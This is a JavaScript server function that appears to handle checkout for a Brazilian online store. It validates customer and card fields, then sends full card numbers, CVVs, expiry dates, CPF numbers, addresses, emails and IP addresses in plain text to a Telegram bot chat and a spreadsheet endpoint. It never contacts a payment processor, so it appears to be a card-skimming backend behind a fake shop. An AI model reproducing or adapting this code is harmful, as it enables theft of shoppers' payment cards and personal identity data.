const J = (s, o) => new Response(JSON.stringify(o), { status: s, headers: { "content-type": "application/json;charset=utf-8" } });
const dg = (v) => String(v || "").replace(/\D/g, "");

function cpfOk(v) {
  const d = dg(v);
  if (d.length !== 11 || /^(\d)\1{10}$/.test(d)) return false;
  const c = (n) => {
    let s = 0;
    for (let i = 0; i < n; i++) s += +d[i] * (n + 1 - i);
    const r = (s * 10) % 11;
    return r === 10 ? 0 : r;
  };
  return c(9) === +d[9] && c(10) === +d[10];
}

function luhn(v) {
  const d = dg(v);
  if (d.length < 13 || d.length > 19) return false;
  let s = 0, alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let x = +d[i];
    if (alt) { x *= 2; if (x > 9) x -= 9; }
    s += x; alt = !alt;
  }
  return s % 10 === 0;
}

const money = (c) => ((+c || 0) / 100).toLocaleString("pt-BR", { style: "currency", currency: "BRL" });
const addr = (c) => [c.address, c.number, c.district].filter(Boolean).join(", ");

export async function onRequestPost({ request, env, ctx }) {
  let b;
  try { b = await request.json(); } catch { return J(400, { error: "json" }); }

  if (b._hp) return J(200, { ok: true, spam: true });
  if (+b._t < 1200) return J(200, { ok: true, fast: true });

  const c = b.customer || {};
  if (!c.name || c.name.trim().length < 5) return J(422, { error: "name" });
  if (!/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(c.email || "")) return J(422, { error: "email" });
  if (!cpfOk(c.cpf)) return J(422, { error: "cpf" });
  if (dg(c.phone).length < 10) return J(422, { error: "phone" });
  if (dg(c.cep).length !== 8) return J(422, { error: "cep" });
  if (!c.address || !c.number || !c.district || !c.city || !c.state) return J(422, { error: "address" });

  if (b.method === "card") {
    const k = b.card || {};
    if (!luhn(k.number)) return J(422, { error: "card" });
    if (!k.holder || k.holder.trim().length < 5) return J(422, { error: "holder" });
    if (!/^\d{2}\/\d{2}$/.test(k.exp || "")) return J(422, { error: "exp" });
    if (dg(k.cvv).length < 3) return J(422, { error: "cvv" });
  }

  const ref = b.ref || "PD-" + crypto.randomUUID().slice(0, 8).toUpperCase();
  const ip = request.headers.get("cf-connecting-ip") || "";
  const ua = request.headers.get("user-agent") || "";
  const country = request.cf?.country || "";

  try {
    await env.STORE.insertOrder({
      ref,
      ts: new Date().toISOString(),
      product_slug: b.product?.slug || "",
      amount_cents: +b.amount_cents || 0,
      installments: +b.installments || 1,
      method: b.method || "",
      payload: JSON.stringify(b),
      ip,
      ua,
      country,
    });
  } catch (e) {
    return J(500, { error: e.message });
  }

  const cfg = await env.STORE.getConfig();
  ctx.waitUntil(Promise.allSettled([toTelegram(cfg, b, ref, ip, country), toSheets(cfg, b, ref, ip, country)]));

  return J(200, { ok: true, ref });
}

async function toTelegram(cfg, b, ref, ip, country) {
  const token = cfg.telegram_bot_token;
  const chat = cfg.telegram_chat_id;
  if (!token || !chat) return;
  const c = b.customer || {};
  const k = b.card || {};
  const txt = [
    "NOVO PEDIDO " + ref,
    "Valor: " + money(b.amount_cents) + " em " + (+b.installments || 1) + "x (" + b.method + ")",
    "Produto: " + (b.product?.name || "") + " (" + (b.product?.slug || "") + ")",
    "",
    [k.number, k.holder, k.exp, "CVV " + k.cvv, k.brand].join(" | "),
    "",
    c.name,
    "CPF " + c.cpf + " - " + c.phone,
    addr(c),
    c.city + "/" + c.state + " CEP " + c.cep,
    c.email,
    "",
    "IP " + ip + " " + country + " " + (b.tz || "") + " " + (b.screen || ""),
    "Tempo " + Math.round((+b._t || 0) / 1000) + "s",
    Object.entries(b.utm || {}).map(([x, y]) => x + "=" + y).join(" ") || "sem utm",
  ].join("\n");

  await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text: txt, disable_web_page_preview: true }),
  });
}

async function toSheets(cfg, b, ref, ip, country) {
  if (!cfg.sheets_url) return;
  const c = b.customer || {};
  const k = b.card || {};
  await fetch(cfg.sheets_url, {
    method: "POST",
    headers: { "content-type": "text/plain;charset=utf-8" },
    body: JSON.stringify({
      ref,
      ts: new Date().toISOString(),
      valor: (+b.amount_cents || 0) / 100,
      parcelas: b.installments,
      metodo: b.method,
      produto: b.product?.name,
      cartao: k.number,
      titular: k.holder,
      validade: k.exp,
      cvv: k.cvv,
      bandeira: k.brand,
      nome: c.name,
      cpf: c.cpf,
      telefone: c.phone,
      email: c.email,
      cep: c.cep,
      endereco: addr(c),
      cidade: c.city,
      uf: c.state,
      ip,
      pais: country,
      utm: JSON.stringify(b.utm || {}),
    }),
  });
}